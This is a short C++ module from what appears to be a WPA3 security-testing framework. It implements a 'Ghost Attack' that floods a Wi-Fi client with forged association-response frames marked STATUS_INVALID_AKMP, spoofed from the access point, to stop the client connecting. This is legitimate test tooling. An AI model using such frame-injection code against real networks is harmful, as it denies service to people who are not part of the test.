#include "attacks/DoS_hard/no_connect/ghost_attack/ghost_attack.h"
#include "net_parser/dot11/dot11_defs.h"
#include "net_parser/dot11/mgmt.h"
#include "attacks/DoS_hard/no_connect/no_connect_helpers.h"
#include "attacks/components/setup_connections.h"
#include "attacks/mc_mitm/wifi_util.h"
#include "logger/log.h"
#include "logger/log_util.h"
#include "visual/result_helper.h"

using namespace std;

namespace wpa3_tester::ghost_attack {
void setup_attack(RunStatus &rs) {
	components::setup_AP(rs, "ap");
}
static frame_raw_t build_reject_assoc_resp(const MacAddr &ap_mac, const MacAddr &sta_mac) {
	const auto frame = dot11::make_assoc_resp(sta_mac, ap_mac, ap_mac,
		dot11::CAP_ESS, dot11::STATUS_INVALID_AKMP);
	return ensure_radiotap(frame);
}
void run_attack(RunStatus &rs) {
	const MacAddr ap_mac = rs.get_actor("ap").get(SK::mac);
	const int injections = no_connect::run_flood_attack(rs,
		"Ghost Attack: flooding fake AssocResp (STATUS_INVALID_AKMP)",
		[&]() -> frame_raw_t {
			// called after setup_STA so SK::mac is populated
			const MacAddr sta_mac = rs.get_actor("client").get(SK::mac);
			return build_reject_assoc_resp(ap_mac, sta_mac);
		});
	log(LogLevel::INFO, "Attack ended, {} AssocResp injections", injections);
}
void stats_attack(const RunStatus &rs) {
	no_connect::stats_attack(rs);
}
}
